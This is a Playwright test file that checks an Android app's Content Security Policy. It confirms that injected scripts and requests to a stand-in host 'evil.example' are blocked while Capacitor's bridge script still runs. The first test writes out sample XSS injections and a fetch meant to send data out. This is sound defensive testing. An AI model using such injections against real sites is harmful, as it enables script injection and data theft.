import { readFileSync } from 'node:fs'
import { join } from 'node:path'
import type { Page } from '@playwright/test'
import { androidPolicy } from '../policy'
import { CRASH_REPORTS } from './crashes/address'
import { expect, test } from './signed-in'

const CAPACITOR = join(import.meta.dirname, '../node_modules/@capacitor/android/capacitor/src/main')
const javaOf = (name: string) =>
  readFileSync(join(CAPACITOR, 'java/com/getcapacitor', `${name}.java`), 'utf8')
const bridge = readFileSync(join(CAPACITOR, 'assets/native-bridge.js'), 'utf8')

declare global {
  interface Window {
    ran?: string[]
  }
}
const today = (page: Page) => page.getByRole('heading', { level: 1, name: 'Today' })

/** As Capacitor does it for a WebView that can't run scripts at the start of a document. */
async function withScriptInPage(page: Page, script: string) {
  await page.route(
    (url) => url.pathname === '/',
    async (route) => {
      const answer = await route.fetch()
      const html = await answer.text()
      const at = html.indexOf('<head>') + '<head>'.length
      const body = `${html.slice(0, at)}\n<script type="text/javascript">${script}</script>\n${html.slice(at)}`
      await route.fulfill({ response: answer, body })
    },
  )
}

test('foreign script doesn’t run in the app for Android, and nothing is sent to another address', async ({
  page,
}) => {
  const reached: string[] = []
  await page.context().route('https://evil.example/**', (route) => {
    reached.push(route.request().url())
    return route.fulfill({ body: '', headers: { 'access-control-allow-origin': '*' } })
  })
  await page.goto('/')
  await expect(today(page)).toBeVisible()
  const tried = await page.evaluate(async () => {
    window.ran = []
    const box = document.createElement('div')
    box.innerHTML = '<img src="/none.png" onerror="ran.push(`attribute`)">'
    const inline = document.createElement('script')
    inline.textContent = 'ran.push("tag")'
    const foreign = document.createElement('script')
    foreign.src = 'https://evil.example/script.js'
    const picture = new Image()
    picture.src = 'https://evil.example/picture.png'
    document.body.append(box, inline, foreign, picture)
    const sent = await fetch('https://evil.example/data').then(
      () => 'sent',
      () => 'refused',
    )
    await new Promise((done) => setTimeout(done, 300))
    return { sent, ran: window.ran }
  })
  expect(tried).toEqual({ sent: 'refused', ran: [] })
  expect(reached).toEqual([])
})

for (const [way, bringIn] of [
  ['in the page', withScriptInPage],
  // A newer WebView runs it before the document, as a test's own scripts are.
  ['before the page', (page: Page, content: string) => page.addInitScript({ content })],
] as const) {
  test(`Capacitor’s own script still runs when it comes ${way}`, async ({ page }) => {
    const refused: string[] = []
    page.on('console', (message) => {
      if (/Content Security Policy/i.test(message.text())) refused.push(message.text())
    })
    await bringIn(page, bridge)
    await page.goto('/')
    await expect(today(page)).toBeVisible()
    const kind = await page.evaluate(
      () => typeof (window as { Capacitor?: { fromNative?: unknown } }).Capacitor?.fromNative,
    )
    expect(kind).toBe('function')
    expect(await page.locator('meta[http-equiv]').getAttribute('content')).toBe(
      // The addresses that playwright.config.ts builds with.
      androidPolicy('https://goalwren.invalid', CRASH_REPORTS),
    )
    expect(refused).toEqual([])
  })
}

test('Capacitor brings its script in as it did when the policy was written', () => {
  expect(javaOf('Bridge')).toContain(
    'WebViewCompat.addDocumentStartJavaScript(webView, injector.getScriptString(), rules)',
  )
  expect(javaOf('JSInjector')).toContain(
    'modifiedHtml.insert(html.indexOf("<head>") + "<head>".length(), "\\n" + js + "\\n")',
  )
})
